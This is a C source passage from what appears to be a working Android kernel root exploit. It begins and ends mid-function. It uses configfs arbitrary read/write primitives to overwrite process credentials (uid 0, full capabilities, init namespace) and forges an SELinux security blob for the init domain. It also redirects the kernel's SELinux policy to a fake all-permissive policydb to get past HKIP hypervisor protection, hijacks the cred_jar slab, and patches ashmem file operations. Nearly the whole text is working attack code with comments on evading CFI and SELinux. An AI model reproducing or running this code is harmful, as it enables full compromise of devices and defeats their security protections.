      uint64_t init_ns = 0;
      configfs_read_once(fd, canon_addr(INIT_CRED) + CRED_USER_NS_OFF, &init_ns,
                         sizeof(init_ns));
      uint32_t big = 0x40000000u;
      configfs_write_once(fd, fobj + CRED_UID_OFF, &big, 4);
      configfs_write_once(fd, fobj + CRED_CAP_INHERITABLE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_PERMITTED_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_EFFECTIVE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_BSET_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_AMBIENT_OFF, &caps, 8);
      if (init_ns) {
        configfs_write_once(fd, fobj + CRED_USER_NS_OFF, &init_ns, 8);
      }
      uint64_t z4 = 0;
      /* Only the uid family is zeroed here; the gid transition is driven by
       * the worker's setresgid() commit, so a gid-0 cred is never paired with
       * a clear gid bit. */
      ssize_t u4, uc, u14, u1c;
      u4 = configfs_write_once(fd, fobj + 0x04, &z4, 4);
      uc = configfs_write_once(fd, fobj + 0x0c, &z4, 4);
      u14 = configfs_write_once(fd, fobj + 0x14, &z4, 4);
      u1c = configfs_write_once(fd, fobj + 0x1c, &z4, 4);

      uint64_t ns_back = 0;
      configfs_read_once(fd, fobj + 0x88, &ns_back, 8);
      configfs_read_once(fd, fobj + 0x04, &readback_uid, 8);
      pr_info("fk3: patch uid=%zd/%zd/%zd/%zd userns=%016llx want=%016llx "
              "uidgid_back=%016llx\n",
              u4, uc, u14, u1c, (unsigned long long)ns_back,
              (unsigned long long)init_ns, (unsigned long long)readback_uid);
      patched = (u4 > 0 && u14 > 0);
    }
    /* Let the worker fork the relay now that fobj carries uid 0; otherwise the
     * relay inherits a private copy of the pre-patch cred (uid 65534). */
    if (svc_mode && pshm) {
      pshm->gid0_orig_sec = orig_sec;
      pshm->gid0_stage = 0;
      pshm->go = 1;
      pr_info("fk3: go uid=%u gid=%u (worker starts gid0 hand-off)\n", getuid(),
              getgid());
      fsync(1);
    }


    if (svc_mode && patched && pshm) {
      unsigned svc_sid = 810;   /* u:r:vold:s0: /data dir+file read, exec */
      const char *sv = getenv("SVC_SID");
      if (sv && *sv) {
        svc_sid = (unsigned)strtoul(sv, NULL, 0);
      }
      /* The fabricated task_security_struct is referenced by cred->security.
       * Keep it in the persistent .bss scratch too: even if the worker is
       * SIGKILLed by init's adbd cgroup kill, this memory is never freed, so
       * no put_cred_rcu -> security_cred_free -> kfree(page) can happen. */
      uintptr_t scratch = hvc3_scratch(fd);
      uintptr_t tsec = scratch ? (scratch + SCR_TSEC_OFF)
                               : (page_base + 0x2400);
      /* SVC_FINAL_INIT=1: keep the fake blob (all u32 = svc_sid) as the final
       * cred->security instead of restoring the inherited shell blob, so the
       * relay/worker stay in that domain.  With svc_sid=73 this yields
       * u:r:init:s0; exec_sid==sid also forces init on execve (no transition
       * to shell).  Default keeps the old shell-SID behaviour. */
      const char *env_fi = getenv("SVC_FINAL_INIT");
      int keep_final_sid = env_fi && strcmp(env_fi, "0") != 0;
      /* wait until the worker's shell-SID relay has forked (its creds are a
       * copy taken before we switch fobj->security). */
      pr_info("rootsvc: relay_ready=%u, installing sid=%u\n",
              (unsigned)pshm->relay_ready, svc_sid);
      fsync(1);
      /* Policy facts verified from the shipped CIL:
       *   - init has ZERO (file ... execute_no_trans) allow rules for any type
       *   - there is no (type_transition init <x> process init)
       * So an init-domain execve only passes because hvc3_fake_policydb
       * (below) redirects selinux_state.policy to our fake policydb whose
       * permissive_map covers EVERY type: the kernel still performs the real
       * type_transitions, but every landing domain computes permissive.
       * exec_sid=0 here: no transition override -- children follow the real
       * type_transitions (shell/toolbox), whose DISPLAY names hvc3 renames
       * via the fake policydb's sym_val_to_name[SYM_TYPES] copy when
       * SVC_CTX_NAME is on (see hvc3_custom_ctx). */
      uint32_t lbs_cred = 0;
      configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x2621088ULL),
                         &lbs_cred, sizeof(lbs_cred));
      if (lbs_cred > 0x28) {
        lbs_cred = 0;
      }
      unsigned char blob[0x40];
      memset(blob, 0, sizeof(blob));
      put32(blob, lbs_cred + 0, svc_sid); /* osid     */
      put32(blob, lbs_cred + 4, svc_sid); /* sid      */
      put32(blob, lbs_cred + 8, 0);       /* exec_sid */
      configfs_write_once(fd, tsec, blob, sizeof(blob));
      pr_info("rootsvc: tsec blob lbs=%u osid/sid=%u exec_sid=0\n",
              lbs_cred, svc_sid);
      fsync(1);
      uint64_t tsp = (uint64_t)tsec;
      configfs_write_once(fd, fobj_p + 0x78, &tsp, sizeof(tsp));
      /* Immortalize the fake cred: prepare_creds() below resets usage, but if
       * anything kills this task before that, put_cred() must never reach
       * security_cred_free()/kfree() on our blob. */
      uint32_t immortal = 0x40000000u;
      ssize_t iw = configfs_write_once(fd, fobj_p, &immortal,
                                       sizeof(immortal));
      if (iw != (ssize_t)sizeof(immortal) && scratch) {
        /* Cannot pin the cred: fall back to the old held-page blob so kfree
         * would at least hit a page (no better), and keep going. */
        uintptr_t ptsec = page_base + 0x2400;
        configfs_write_once(fd, ptsec, blob, sizeof(blob));
        uint64_t pts = (uint64_t)ptsec;
        configfs_write_once(fd, fobj_p + 0x78, &pts, sizeof(pts));
        tsec = ptsec;
        tsp = pts;
        pr_warning("rootsvc: cred usage write failed -> page-tsec (UNSAFE)\n");
      }
      pr_info("rootsvc: tsec=%016llx immortal_usage=0x%x (write=%zd)\n",
              (unsigned long long)tsec, immortal, (ssize_t)iw);

      /* Scan sidtab safely to obtain exact runtime SIDs */
      struct resolved_sids rs;
      scan_sidtab(fd, &rs);


      pshm->svc_go = 1;
      pr_success("rootsvc: service sid=%u installed (uid=0, relay+worker)\n",
                 svc_sid);
      fsync(1);
      {
        /* Drive the two-phase cred_jar hand-off. */
        uint64_t real_jar = 0;
        for (int t = 0; t < 2000 && pshm->gid0_stage < 1; t++) {
          usleep(5000);
        }
        pr_info("rootsvc: worker stage=%u setresgid=%d errno=%d uid=%u gid=%u\n",
                (unsigned)pshm->gid0_stage, (int)pshm->gid0_sg, errno,
                (unsigned)pshm->gid0_uid, (unsigned)pshm->gid0_gid);
        fsync(1);
        int armed = gid0_arm_fake_jar(fd, &real_jar);
        if (armed) {
          /* signal FIRST: no log/fsync between arm and gid_r1 -- the
           * window stays open until the worker's cred is allocated and
           * restored below. */
          pshm->gid_r1 = 1;
          pr_info("rootsvc: arm=%d real_jar=%016llx orig_sec=%016llx\n", armed,
                  (unsigned long long)real_jar, (unsigned long long)orig_sec);
          if (keep_final_sid) {
            uint64_t tsp2 = (uint64_t)tsec;
            configfs_write_once(fd, fobj_p + 0x78, &tsp2, sizeof(tsp2));
            uint64_t rj = real_jar;
            configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
            pr_success("rootsvc: fobj->security=tsec sid=%u (instant rj restore)\n",
                       svc_sid);
            for (int t = 0; t < 100000 && !pshm->gid_r1_done; t++) {
              usleep(100);
            }
            /* The r1 commit rewrote fobj via prepare_creds(): re-install both
             * the sid blob and the immortal usage on the LIVE cred.  Only then
             * may the worker be killed without a put_cred -> kfree(.bss). */
            uint64_t tsp3 = (uint64_t)tsec;
            configfs_write_once(fd, fobj_p + 0x78, &tsp3, sizeof(tsp3));
            configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
            pr_success("rootsvc: live cred pinned tsec=%016llx usage=0x%x\n",
                       (unsigned long long)tsec, immortal);
            pshm->gid_r2 = 1;
            for (int t = 0; t < 2000 && !pshm->gid_r2_done; t++) {
              usleep(5000);
            }
            pr_info("rootsvc: init-mode r2 real-cred commit rs=%d uid=%u\n",
                    (int)pshm->gid0_rs, (unsigned)pshm->gid0_uid);
          } else {
            /* Tight poll: the fake-jar window stays open until r1_done +
             * restore; a foreign CPU allocating a cred here walks the fake
             * cpu_slab and panics.  100us granularity, not 5ms. */
            for (int t = 0; t < 100000 && !pshm->gid_r1_done; t++) {
              usleep(100);
            }
            gid0_finish_fake_jar(fd, real_jar, (uintptr_t)orig_sec, fobj_p);
            /* Same pin for the non-init mode: the r2 commit puts the old
             * (page-backed) fobj cred, which must not reach kmem_cache_free. */
            configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
            pshm->gid_r2 = 1;
            for (int t = 0; t < 2000 && !pshm->gid_r2_done; t++) {
              usleep(5000);
            }
          }
          pr_info("rootsvc: final security=%s (blob kept=%d, tsec=%016llx)\n",
                  keep_final_sid
                      ? (pshm->gid0_rs
                             ? "real-blob"
                             : (scratch ? "bss-tsec" : "page-tsec"))
                      : "orig",
                  keep_final_sid ? 1 : 0, (unsigned long long)tsec);
        }
        for (int t = 0; t < 1200 && !pshm->relay_ready; t++) {
          usleep(5000);
        }
        pr_success("rootsvc: ready armed=%d setresgid=%d setgroups=%d recommit=%d "
                   "uid=%u gid=%u relay=%u (stage2 mode, avc path removed)\n",
                   armed, (int)pshm->gid0_sg, (int)pshm->gid0_gr,
                   (int)pshm->gid0_rs, (unsigned)pshm->gid0_uid,
                   (unsigned)pshm->gid0_gid, (unsigned)pshm->relay_ready);
        fsync(1);

        /* REAL enforcement-layer permissions.  The selinux_pool (policydb,
         * permissive_map, avtab) is Stage-2 write-protected by the HKIP
         * hypervisor (verified: alias writes are silently dropped, direct
         * pool-VA writes Oops 9600004f) -- pool edits are impossible.
         * Strategy (hvc3): copy the policydb header into our own writable
         * page with a DENSE permissive ebitmap, redirect selinux_state.policy
         * (.data, writable) at the fake, and flush the AVC cache so every
         * future decision is recomputed through our permissive bits.
         * The threshold pin below stops LRU churn of the (now permissive)
         * cached decisions. */
        const char *perm_env = getenv("SVC_PERM");
        int perm_on = !perm_env || strcmp(perm_env, "0") != 0;
        uint64_t pol_ptr = 0;
        {
          uintptr_t st_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
          configfs_read_once(fd, st_a + SELINUX_POLICY_OFF, &pol_ptr, 8);
        }
        if (perm_on) {
          /* SVC_HVC3 (default ON): fake-policydb redirect -- the working
           * real-permission path (init + toolbox/shell/su permissive). */
          const char *h3e = getenv("SVC_HVC3");
          if ((!h3e || strcmp(h3e, "0") != 0) && rs.init_type && pol_ptr &&
              (pol_ptr >> 48) == 0xffffULL) {
            hvc3_fake_policydb(fd, page_base, pol_ptr, rs.init_type);
          }
          /* detach the dangling pi_blocked_on so no future PI walk can
           * re-enter our consumed fake tree */
          /* PI cleanup needs a raw write to task_struct (a slab object):
           * the hvc/configfs path IS copy_to_user -> HARDENED_USERCOPY BUG
           * (pstore 382s usercopy_abort).  Only the EL1 ret-chain (SVC_HVC)
           * can do it; keep it opt-in until that path is re-enabled. */
          const char *pce = getenv("SVC_PI_CLEAN");
          if (pce && strcmp(pce, "1") == 0)
            hvc3_pi_cleanup(fd, page_base, g_exp64_pid);
          pr_success("rootsvc: hvc3 permissive live tsec=%016llx init=%u\n",
                     (unsigned long long)tsec, svc_sid);
          pshm->perm_ok = 1;
          fsync(1);
        }
      }
      root_child_done = 1;
      atomic_store(&cfi_stage_done, 1);
      SYSCHK(close(fd));
      return 1;
    }

    char go = patched ? 'G' : 'N';
    if (pg[1] >= 0) {
      ssize_t gw = write(pg[1], &go, 1);
      (void)gw;
      close(pg[1]);
    }
    pr_info("fk3: released go=%c\n", go);
    fsync(1);

    char rbuf[256];
    memset(rbuf, 0, sizeof(rbuf));
    int got = 0;
    for (int t = 0; t < 50; t++) {
      int rf = open("/dev/.hagisk_dev/ROOT_SUCCESS", O_RDONLY);
      if (rf >= 0) {
        ssize_t rn = read(rf, rbuf, sizeof(rbuf) - 1);
        close(rf);
        if (rn > 0) {
          got = 1;
          break;
        }
      }
      usleep(100000);
    }
    pr_success("fk3: ROOT_SUCCESS read=%d content=\"%s\"\n", got, rbuf);
    if (got && (strstr(rbuf, "UID=0") || strstr(rbuf, "uid=0"))) {
      root_child_done = 1;
      pr_success("fk3: REAL uid=0 verified on device\n");
    }
    atomic_store(&cfi_stage_done, 1);
    SYSCHK(close(fd));
    return 1;
  }



  pr_info("cfi step: pipe/root stage\n");
  int installed = 0;
  pipe_stage_attempts = 0;


  if (!installed) {
    pr_info("cfi step: root install via configfs primitives\n");
    installed = install_android_root(fd);
    if (!installed) {
      /* Structural blocker: retrying inside the same process only piles up
       * KernelSnitch sprays and parked children until the device panics. */
      pr_warning("cfi: root stage blocked, aborting route (no retry)\n");
      atomic_store(&exploit_abort, 1);
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  if (ra != (ssize_t)sizeof(after) || after != canon_addr(ASHMEM_FOPS)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner) &&
      restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (cfi_attempts >= CFI_MAX_ATTEMPTS) {
    pr_warning("cfi: hit CFI_MAX_ATTEMPTS=%d, stopping route\n",
               CFI_MAX_ATTEMPTS);
    atomic_store(&exploit_abort, 1);
  }
  pr_warning("cfi stage failed step=%d errno=%d dirty=%d can_read_back=%d "
             "write_ret=%zd restore_ret=%zd owner_ret=%zd attempts=%d\n",
             cfi_last_step, cfi_last_errno, dirty, can_read_back,
             cfi_write_ret, cfi_restore_ret, cfi_owner_ret, cfi_attempts);
  /* dirty only tracks THIS stage's write; the exp64 chain already installed
   * fake_fops into ashmem_misc.fops before CFI ever ran (g_exp64_pid set on
   * chain completion).  A step-4 ENOTTY with dirty=0 left the fake table
   * live -> vendor HAL opened /dev/ashmem -> try_module_get(garbage owner)
   * -> Oops panic (pstore 170s).  Restore whenever the chain landed. */
  int restore_ok = not_hijacked || !(dirty || g_exp64_pid > 0);
  if (!restore_ok) {
    uint64_t original_fops_fail = canon_addr(ASHMEM_FOPS);
    /* A single pwrite occasionally returns EINVAL after the failed chain
     * (stale forged buffer); retry a few times before declaring poison. */
    for (int i = 0; i < 3 && !restore_ok; i++) {
      errno = 0;
      cfi_restore_ret = configfs_write_once(
          fd, misc_fops, &original_fops_fail, sizeof(original_fops_fail));
      if (cfi_restore_ret == (ssize_t)sizeof(original_fops_fail)) {
        restore_ok = 1;
      } else {
        usleep(1000);
      }
    }
    pr_warning("cfi fail-path restore misc_fops=%016zx <- %016llx ret=%zd "
               "errno=%d ok=%d\n", misc_fops,
               (unsigned long long)original_fops_fail, cfi_restore_ret, errno,
               restore_ok);
    if (can_read_back && restore_ok) {
      uint64_t after_fail = 0;
      if (configfs_read_once(fd, misc_fops, &after_fail, sizeof(after_fail)) ==
          (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
        if (after_fail != original_fops_fail) {
          restore_ok = 0;
        }
      }
    }
    /* Even on failure make the fake table itself harmless for any file that
     * was opened while it was installed: a NULL owner makes try_module_get()
     * a no-op (the old pstore 170s Oops). */
    uint64_t null_owner_fail = 0;
    cfi_owner_ret = configfs_write_once(
        fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
  }
  if (!restore_ok) {
    pr_warning("cfi restore failed: misc_fops left patched; no retry this "
               "boot\n");
    cfi_restore_failed = 1;
    /* Hard stop: the cfi_thread loops until exploit_abort or success.  With
     * misc_fops still patched, another iteration would open /dev/ashmem on a
     * NULL/garbage f_op and die in filp_close (CFI -> blackbox reboot). */
    atomic_store(&exploit_abort, 1);
  }
  SYSCHK(close(fd));
  return 0;
}
